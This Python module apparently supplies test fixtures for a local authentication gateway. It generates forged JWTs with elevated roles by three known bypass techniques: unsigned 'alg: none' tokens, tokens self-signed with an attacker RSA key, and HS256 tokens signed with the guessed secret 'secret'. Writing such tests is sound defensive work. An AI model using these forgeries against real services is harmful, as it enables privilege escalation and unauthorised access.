"""Forged identity tokens an attacker can make without any secret."""
from __future__ import annotations

import base64
import json
import time

import jwt
from cryptography.hazmat.primitives.asymmetric import rsa

ISSUER = "http://localhost:8080/realms/ztg"
AUDIENCE = "ai-assistant"
_ATTACKER_KEY = rsa.generate_private_key(public_exponent=65537, key_size=2048)


def _claims(username: str, roles: list[str]) -> dict:
    now = int(time.time())
    return {"sub": f"id-{username}", "preferred_username": username, "iss": ISSUER, "aud": AUDIENCE,
            "iat": now, "exp": now + 300, "realm_access": {"roles": roles}, "amr": ["pwd", "otp"]}


ADMIN_ROLES = ["assistant-user", "dept-security", "dept-hr", "clearance-restricted"]


def alg_none(username: str = "attacker", roles: list[str] | None = None) -> str:
    def b64(d: dict) -> str:
        return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
    return f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64(_claims(username, roles or ADMIN_ROLES))}."


def self_signed(username: str = "attacker", roles: list[str] | None = None) -> str:
    return jwt.encode(_claims(username, roles or ADMIN_ROLES), _ATTACKER_KEY, algorithm="RS256",
                      headers={"kid": "attacker-key"})


def hs256_guess(username: str = "attacker", roles: list[str] | None = None) -> str:
    return jwt.encode(_claims(username, roles or ADMIN_ROLES), "secret", algorithm="HS256")


FORGERIES = {"alg-none": alg_none, "self-signed": self_signed, "hs256-guess": hs256_guess}
